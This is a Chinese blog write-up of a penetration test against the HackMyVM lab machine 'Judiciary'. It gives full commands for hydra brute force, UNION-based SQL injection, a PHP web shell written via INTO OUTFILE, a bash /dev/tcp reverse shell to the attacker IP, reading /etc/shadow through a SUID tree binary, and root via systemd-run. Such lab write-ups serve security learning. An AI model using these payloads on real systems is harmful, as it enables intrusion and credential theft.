+++
date = '2026-12-22T20:31:57+08:00'
draft = false
title = '[HMV]Judiciary渗透记录'
tags = ['渗透','HackMyVM','SQLi']
categories = ["靶机渗透"]
+++

![](https://hackmyvm.eu/static/images/vm/judiciary.png)

## 主机发现&端口扫描

攻击机IP: 10.10.10.3  
靶机IP: 10.10.10.41

```shell
┌──(kali㉿kali)-[~/Judiciary]
└─$ sudo arp-scan -l
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 10.10.10.3
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.10.10.1      00:50:56:c0:00:08       VMware, Inc.
10.10.10.2      00:50:56:fc:41:2a       VMware, Inc.
10.10.10.41     00:0c:29:01:15:54       VMware, Inc.
10.10.10.254    00:50:56:e2:2f:0a       VMware, Inc.

5 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 1.959 seconds (130.68 hosts/sec). 4 responded
```

探测开放端口

```shell
┌──(kali㉿kali)-[~/Judiciary]
└─$ nmap -Pn -sT --min-rate 10000 -p- 10.10.10.41
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-22 20:34 +0800
Nmap scan report for 10.10.10.41
Host is up (0.00051s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 1.87 seconds
```

详细扫描

```shell
┌──(kali㉿kali)-[~/Judiciary]
└─$ nmap -Pn -sTVC -O -p22,80,1 10.10.10.41
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-22 20:41 +0800
Nmap scan report for 10.10.10.41
Host is up (0.00045s latency).

PORT   STATE  SERVICE VERSION
1/tcp  closed tcpmux
22/tcp open   ssh     OpenSSH 10.2p1 Ubuntu 2ubuntu3.6 (Ubuntu Linux; protocol 2.0)
80/tcp open   http    Apache httpd 2.4.66 ((Ubuntu))
|_http-server-header: Apache/2.4.66 (Ubuntu)
|_http-title: Home - The Judiciary Portal
MAC Address: 00:0C:29:01:15:54 (VMware)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.991%E=4%D=12/22%OT=22%CT=1%CU=33878%PV=Y%DS=1%DC=D%G=Y%M=000C29
OS:%TM=6B2A7017%P=x86_64-pc-linux-gnu)SEQ(SP=102%GCD=1%ISR=10E%TI=Z%CI=Z%TS
OS:=22)SEQ(SP=104%GCD=1%ISR=10D%TI=Z%CI=Z%TS=21)SEQ(SP=104%GCD=2%ISR=10A%TI
OS:=Z%CI=Z%TS=21)SEQ(SP=105%GCD=1%ISR=106%TI=Z%CI=Z%TS=22)SEQ(SP=105%GCD=1%
OS:ISR=109%TI=Z%CI=Z%TS=22)OPS(O1=M5B4ST11NW9%O2=M5B4ST11NW9%O3=M5B4NNT11NW
OS:9%O4=M5B4ST11NW9%O5=M5B4ST11NW9%O6=M5B4ST11)WIN(W1=FE88%W2=FE88%W3=FE88%
OS:W4=FE88%W5=FE88%W6=FE88)ECN(R=Y%DF=Y%T=40%W=FAF0%O=M5B4NNSNW9%CC=Y%Q=)T1
OS:(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%
OS:S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B
OS:1C2A1A3%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T7(R=Y%DF=
OS:Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1C2A1A3%Q=)U1(R=Y%DF=N%T=40%IPL=164%UN=0
OS:%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=N)IE(R=Y%DFI=N%T=40%CD=S)

Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 18.60 seconds
```

漏洞扫描

```shell
┌──(kali㉿kali)-[~/Judiciary]
└─$ nmap -Pn --script=vuln -p22,80 10.10.10.41
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-22 20:42 +0800
Nmap scan report for 10.10.10.41
Host is up (0.00038s latency).

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
|_http-vuln-cve2017-1001000: ERROR: Script execution failed (use -d to debug)
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
| http-cookie-flags:
|   /login.php:
|     PHPSESSID:
|_      httponly flag not set
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-csrf:
| Spidering limited to: maxdepth=3; maxpagecount=20; withinhost=10.10.10.41
|   Found the following possible CSRF vulnerabilities:
|
|     Path: http://10.10.10.41:80/login.php
|     Form id: username
|     Form action: login.php
|
|     Path: http://10.10.10.41:80/jurisprudence.php
|     Form id:
|_    Form action: #
| http-enum:
|   /login.php: Possible admin folder
|   /css/: Potentially interesting directory w/ listing on 'apache/2.4.66 (ubuntu)'
|   /img/: Potentially interesting directory w/ listing on 'apache/2.4.66 (ubuntu)'
|   /js/: Potentially interesting directory w/ listing on 'apache/2.4.66 (ubuntu)'
|_  /uploads/: Potentially interesting directory w/ listing on 'apache/2.4.66 (ubuntu)'
MAC Address: 00:0C:29:01:15:54 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 31.67 seconds
```

## Web渗透

### 密码爆破与exp使用

访问80服务

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Judiciary/%E4%B8%BB%E9%A1%B5.avif)

根据主页的新闻, 可知有一个关于黑客组织`NullSec`的档案`ZA-2026-4401`

访问/uploads/, 发现对应编号的文件夹

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Judiciary/uploads.avif)

进入后找到一个exp备份

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Judiciary/%E5%8F%91%E7%8E%B0exp.avif)

看了一下代码内容和帮助, 应该是用于获得反弹shell的

```shell
┌──(kali㉿kali)-[~/Judiciary]
└─$ python nullsec_exploit.py 
Usage: python3 nullsec_exploit.py <XXXX> <PHPSESSID> <LHOST> <LPORT>
Example: python3 nullsec_exploit.py 1234 abcde12345... 10.0.2.15 4444
```

想要利用应该需要一个有效的登录Session

```python
full_bar_number = f"BAR-{bar_suffix}-NL"
target_url = "http://judiciary.hmv"
session_cookie = {"PHPSESSID": session_id}
```

访问login面板, 发现用户名正是Bar-{bar_suffix}-NL形式

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Judiciary/login%E9%9D%A2%E6%9D%BF.avif)

点开主页的新闻, 发现一个用户名`BAR-1337-NL`

从rockyou提取法律主题密码

```shell
cat /usr/share/wordlists/rockyou.txt | grep -Ei "Judiciary|law|justice|legislation|legal" > dict
```

使用hydra爆破

```shell
hydra -l BAR-1337-NL -P dict 10.10.10.41 http-post-form "/login.php:username=^USER^&password=^PASS^:Invalid BAR-ID identifier or password verification failed."
```

发现密码`thebestlawyer`

```text
[80][http-post-form] host: 10.10.10.41   login: BAR-1337-NL   password: thebestlawyer
```

使用密码进行登录

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Judiciary/%E7%99%BB%E5%BD%95%E6%88%90%E5%8A%9F.avif)

攻击机开启监听, 尝试使用exp, 但没有成功, 很可能是因为已经修复了漏洞

```shell
python nullsec_exploit.py 1337 c1086d19fec6c19e5e5b215894cee1a7 10.10.10.3 4444
```

随便点开一个档案, 在右侧发现文件上传功能

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Judiciary/%E5%8F%91%E7%8E%B0%E4%B8%8A%E4%BC%A0%E6%8C%89%E9%92%AE.avif)

尝试上传一句话木马, 被WAF拦截, 提示当前为只读模式, 文件上传功能被暂停

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Judiciary/%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E8%A2%AB%E6%8B%A6%E6%88%AA.avif)

### SQL注入

发现页面有搜索功能, 尝试常见SQL注入Payload, 发现存在布尔型SQL注入

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Judiciary/%E5%8F%91%E7%8E%B0SQL%E6%B3%A8%E5%85%A5.avif)

使用`order by`探测表列数, 发现当超过2时会返回500错误, 这说明当前表有两列

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Judiciary/orderby2.avif)

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Judiciary/orderby3.avif)

使用`NullSec' UNION SELECT VERSION(), NULL-- -`得到当前数据库版本, 这说明存在联合查询注入

```text
11.8.6-MariaDB-5ubuntu0.1 from Ubuntu
```

```sql
NullSec' UNION SELECT schema_name, NULL FROM information_schema.schemata -- -
```

得知当前只有两个数据库, 那我们应该就在judiciary_db中

```text
information_schema
judiciary_db
```

```sql
NullSec' UNION SELECT table_name, NULL FROM information_schema.tables WHERE table_schema='judiciary_db' -- -
```

可知有当前数据库有三个表

```text
evidence
cases
staff
```

我们像查看staff表的信息, 先看看有哪些字段

```text
id
username
password_hash
first_name
last_name
role
bar_number
email
```

我们想拿到username和password_hash, 构建注入payload:

```sql
NullSec' UNION SELECT username, password_hash FROM staff -- -
```

返回的结果非常多, 但前4个用户命名规则与剩下的不一样, 重点关注这4个用户:

```text
mlaw
811e4f1295dfd2b79df723d89777c393e6632a4a77c86043d3a794d7adafab10
jcase
0947a23030d02bab9ecf741934b0ff5988e62923f29d7aa0b9db250d5b25e2b7
jmental
e45167cac8e8790c5f64004443f9e309ad52983577c6c731cc85e69333f4d3ff
vdict
08ef27842d43198664322ab536f099be664765ec8c6d784b3388a35f731c6651
```

然而在线查询无果, john也没有爆破出密码, 尝试直接在网站根目录写shell

```sql
' UNION SELECT '<?php system($_GET["cmd"]);?>', 'test' INTO OUTFILE '/var/www/html/shell.php' -- -
```

返回500, 尝试向/uploads/写shell

```sql
' UNION SELECT '<?php system($_GET["cmd"]);?>', 'test' INTO OUTFILE '/var/www/html/uploads/shell.php' -- -
```

成功上传

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Judiciary/%E6%88%90%E5%8A%9F%E4%B8%8A%E4%BC%A0.avif)

攻击机开启监听, 访问`http://10.10.10.41/uploads/shell.php?cmd=bash+-c+%22bash+-i+%3E%26%2Fdev%2Ftcp%2F10.10.10.3%2F4444+0%3E%261%22`即可获得shell

```shell
┌──(kali㉿kali)-[~/Judiciary]
└─$ rlwrap -cAr nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.10.3] from (UNKNOWN) [10.10.10.41] 60170
bash: cannot set terminal process group (1441): Inappropriate ioctl for device
bash: no job control in this shell
www-data@judiciary:/var/www/html/uploads$
```

## 权限提升

来到家目录, 发现没有我们能进入的目录

```shell
www-data@judiciary:/home$ ls -lah
total 24K
drwxr-xr-x  6 root    root    4.0K Oct  4 14:32 .
drwxr-xr-x 20 root    root    4.0K Sep 27 18:28 ..
drwxr-x---  2 jcase   jcase   4.0K Oct  4 14:32 jcase
drwxr-x---  2 jmental jmental 4.0K Oct  4 14:32 jmental
drwxr-x---  2 mlaw    mlaw    4.0K Oct  4 14:32 mlaw
drwxr-x---  5 suedoe  suedoe  4.0K Oct  4 14:41 suedoe
```

查看所有具有SUID位的文件, 发现tree

```shell
www-data@judiciary:/var/www/html$ find / -perm -u=s -type f 2>/dev/null
find / -perm -u=s -type f 2>/dev/null
/usr/lib/openssh/ssh-keysign
/usr/lib/cargo/bin/sudo
/usr/lib/cargo/bin/su
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/bin/tree
/usr/bin/newgrp
/usr/bin/mount
/usr/bin/passwd
/usr/bin/su
/usr/bin/ntfs-3g
/usr/bin/umount
/usr/bin/chfn                   
/usr/bin/sudo.ws
/usr/bin/chsh
/usr/bin/fusermount3
/usr/bin/gpasswd
/snap/core24/2124/usr/bin/chfn
/snap/core24/2124/usr/bin/chsh
/snap/core24/2124/usr/bin/gpasswd
/snap/core24/2124/usr/bin/mount
/snap/core24/2124/usr/bin/newgrp
/snap/core24/2124/usr/bin/passwd
/snap/core24/2124/usr/bin/su
/snap/core24/2124/usr/bin/sudo
/snap/core24/2124/usr/bin/umount
/snap/core24/2124/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/snap/core24/2124/usr/lib/openssh/ssh-keysign
/snap/core24/2124/usr/lib/polkit-1/polkit-agent-helper-1
/snap/core24/1643/usr/bin/chfn
/snap/core24/1643/usr/bin/chsh
/snap/core24/1643/usr/bin/gpasswd
/snap/core24/1643/usr/bin/mount
/snap/core24/1643/usr/bin/newgrp
/snap/core24/1643/usr/bin/passwd
/snap/core24/1643/usr/bin/su
/snap/core24/1643/usr/bin/sudo
/snap/core24/1643/usr/bin/umount
/snap/core24/1643/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/snap/core24/1643/usr/lib/openssh/ssh-keysign
/snap/core24/1643/usr/lib/polkit-1/polkit-agent-helper-1
```

使用tree列出目录内容

```shell
www-data@judiciary:/home$ tree -a
.
├── jcase
│   ├── .bash_logout
│   ├── .bashrc
│   └── .profile
├── jmental
│   ├── .bash_logout
│   ├── .bashrc
│   └── .profile
├── mlaw
│   ├── .bash_logout
│   ├── .bashrc
│   └── .profile
└── suedoe
    ├── .bash_history -> /dev/null
    ├── .bash_logout
    ├── .bashrc
    ├── .cache
    │   └── motd.legal-displayed
    ├── .local
    │   └── share
    │       └── nano
    ├── .profile
    ├── .ssh
    │   └── authorized_keys
    └── user.txt

10 directories, 16 files
```

注意到suedoe目录内存在user.txt; tree还有一个选项`--fromfile`, 可以用它读取文件

```shell
www-data@judiciary:/home$ tree --fromfile suedoe/user.txt
```

```text
suedoe/user.txt
├── \011\011HMV{perjury_in_the_database}
├──
├──
├──
├──                               -  ###
├──                            +####-  +#
├──                          ###   ###   ##
├──                        ### ##  ##### +# #- #+##
├──                       +## ##  # +++ +######
├──                      ##+     ##  +#  ##   #+
├──                    ###+ +###-#####        ####
├──                  ###    ## #######
├──                 #        ##. ### ### -#   +   ###
├──                ###       ## #####          ##+#+ #
├──               +##       ## ##+### ##  #  # #+   ###
├──              ###    ####  ##### # ### #     ###   ##
├──              #+#      ##### ###           #   #  ###
├──             ##     # ##   ###### + ####            ###
├──             ###      ###   #####        +#    #    ##
├──            ##     ###  #   ###+##  ##+              +#+
├──            +#+       ++ ######### +    +##    #     ##
├──           ##     ++#       ###++## ###               ##
├──           ##   +  ###+ #### ###+ ### +#+ +  ++### .  +#+
├──           +##   +    + #####   .+ ## +###     #      ##
├──          ##           +#    ##### +              .#   ##
├──          ##          ##      #######     #  #   -     ###
├──          ##          +##     ## ###                   ##+
├──          ##         ##      #####+##             - +  +#+
├──          ##         ##     ##### #+##    ####    ++   ##
├──          ##     # .#   ##  ########       ##     #    ##
├──          ###    #  ##      #######  #+                ##
├──          ██║██║   ██║██║  ██║██║██║     ██║███████║██████╔╝ ╚████╔╝
├──          ██║██║   ██║██╔══██╗██║██╔════╝██║██╔══██╗██╔══██╗╚██╗ ██╔╝
├──          ██╗██╗   ██╗██████╗ ██╗ ██████╗██╗ █████╗ ██████╗ ██╗   ██╗
├──      ╚════╝  ╚═════╝ ╚═════╝ ╚═╝ ╚═════╝╚═╝╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝
├──     ╚█████╔╝╚██████╔╝██████╔╝██║╚██████╗██║██║  ██║██║  ██║   ██║
└──     ██   ██║██║   ██║██║  ██║██║██║     ██║██╔══██║██╔══██╗  ╚██╔╝

1 directory, 37 files
```

使用tree读取shadow文件, 因为它会把`/`处理为分支, 所以需要手动处理一下

```text
jcase:$y$j9T$w9dh6tKMIFeWrMzukZjOa/$mWO/fQGCxTkqCJfOCIuenTeV3WZncHLmFutOrr2wrR5:20730:0:99999:7:::
jmental:$y$j9T$29SCT5tatLzvIiqsZxCKx./$UBfg/IICOqW6M0ZKf/mlGHUZaXrlUWkknNdRlgojkn/:20730:0:99999:7:::
mlaw:$y$j9T$df1bLGJlkkg.2AixeAUzJ1$G0c.vQ2lNnb/VCm2eUTBZPIRK/u8a9sts7KUfEe7CnB:20730:0:99999:7:::
suedoe:$y$j9T$MLNg6eSO6L91QBZgRx09i/$qEzd6cUNruHeWP8TwFqZkVH46ILfGrLbuYJm7JZH7J2:20730:0:99999:7:::
```

使用john爆破, 发现一组凭据

```text
justice          (suedoe)
```

切换到`suedoe`用户

```shell
www-data@judiciary:/home$ su suedoe
Password: justice

suedoe@judiciary:/home$
```

根据之前的find结果, polkit-agent-helper-1具有SUID位, 可以尝试systemd-run提权

```shell
suedoe@judiciary:~$ systemd-run -S
==== AUTHENTICATING FOR org.freedesktop.systemd1.manage-units ====
Authentication is required to start transient unit 'run-p2850-i8946.service'.
Authenticating as: Sue Doe (suedoe)
Password:
==== AUTHENTICATION COMPLETE ====
Running as unit: run-p2850-i8946.service; invocation ID: 12b7cba1ed4f4e7da94ac654393783ed
Press ^] three times within 1s to disconnect TTY.
root@judiciary:/home/suedoe# id
uid=0(root) gid=0(root) groups=0(root)
```

成功! 查看rootflag

```shell
root@judiciary:/home/suedoe# cd /root;ls -a
.  ..  .bash_history  .bashrc  .local  .mariadb_history  .profile  .ssh  root.txt  snap
root@judiciary:/root# cat root.txt
```

```text

                           +####-  +#
                      +## ##  # +++ +######
                   ###+ +###-#####        ####
                 ###    ## #######
               ###       ## #####          ##+#+ #
             #+#      ##### ###           #   #  ###
            ###      ###   #####        +#    #    ##
           +#+       ++ ######### +    +##    #     ##
          +##   +    + #####   .+ ## +###     #      ##
          ##   +  ###+ #### ###+ ### +#+ +  ++### .  +#+
         ##     # .#   ##  ########       ##     #    ##
         ##           +#    ##### +              .#   ##
         ##          +##     ## ###                   ##+
         ##          ##      #######     #  #   -     ###
         ##         ##      #####+##             - +  +#+
         ##         ##     ##### #+##    ####    ++   ##
         ###    #  ##      #######  #+                ##
          ##     ++#       ###++## ###               ##
           ##     ###  #   ###+##  ##+              +#+
            ##     # ##   ###### + ####            ###
             ###    ####  ##### # ### #     ###   ##
              +##       ## ##+### ##  #  # #+   ###
                #        ##. ### ### -#   +   ###
                       ### ##  ##### +# #- #+##
                     ##+     ##  +#  ##   #+
                         ###   ###   ##
                              -  ###

         ██╗██╗   ██╗██████╗ ██╗ ██████╗██╗ █████╗ ██████╗ ██╗   ██╗
         ██║██║   ██║██╔══██╗██║██╔════╝██║██╔══██╗██╔══██╗╚██╗ ██╔╝
         ██║██║   ██║██║  ██║██║██║     ██║███████║██████╔╝ ╚████╔╝
    ██   ██║██║   ██║██║  ██║██║██║     ██║██╔══██║██╔══██╗  ╚██╔╝
    ╚█████╔╝╚██████╔╝██████╔╝██║╚██████╗██║██║  ██║██║  ██║   ██║
     ╚════╝  ╚═════╝ ╚═════╝ ╚═╝ ╚═════╝╚═╝╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝

    HMV{supreme_court_overruled}
```

后来发现其实这个用户本来就有全部权限了, 不过在反弹shell中好像不能使用sudo -l, 从ssh连就可以

```shell
suedoe@judiciary:~$ sudo -l
[sudo: authenticate] Password:
User suedoe may run the following commands on judiciary:
    (ALL : ALL) ALL
```
